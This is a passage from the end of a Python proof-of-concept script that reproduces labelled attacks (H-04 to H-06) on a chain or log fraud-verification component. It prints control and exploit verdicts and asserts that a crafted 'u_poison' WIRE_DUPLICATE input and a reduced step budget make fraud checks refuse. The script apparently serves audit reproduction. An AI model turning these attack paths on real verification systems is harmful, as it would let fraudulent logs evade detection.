    r_fr_6b_ctrl = v_norm.verify_log_fraud(fraud_6b, sv.ChainView(ch_6b_ctrl))

    print("[H-06 - Asymmetric _step_budget (ex_head=None) & WIRE_DUPLICATE Fraud Immunization]")
    print(f"  6A Control (budget=64):               verify_log_fraud={r_ctrl_6a.verdict}")
    print(f"  6A EXPLOIT (budget=4, stateful seq=5): verify_log_fraud={r_exp_6a.verdict}/{r_exp_6a.refusal_code}")
    print(f"  6B Control (no u_poison):             verify_log_fraud={r_fr_6b_ctrl.verdict}")
    print(f"  6B EXPLOIT (u_poison WIRE_DUPLICATE): cp_b={r_cp2_6b.verdict}, verify_log_fraud={r_fr_6b.verdict}/{r_fr_6b.refusal_code}, closures={len(j_6b.closures)}")

    assert r_ctrl_6a.verdict == "ADMIT"
    assert r_exp_6a.verdict == "REFUSE" and r_exp_6a.refusal_code == "CHAIN_FRAME_INVALID"
    assert r_fr_6b_ctrl.verdict == "ADMIT"
    assert r_cp2_6b.verdict == "ADMIT"
    assert r_fr_6b.verdict == "REFUSE" and r_fr_6b.refusal_code == "WIRE_DUPLICATE" and len(j_6b.closures) == 0


if __name__ == "__main__":
    attack_h04_rbf_peaks_wipe_and_reorg_jump_by_1()
    attack_h05_stateful_handover_deadlock_and_fraud_break()
    attack_h06_step_budget_ex_head_and_wire_duplicate_fraud_immunity()
    print("POC_06_REPRODUCED_OK")
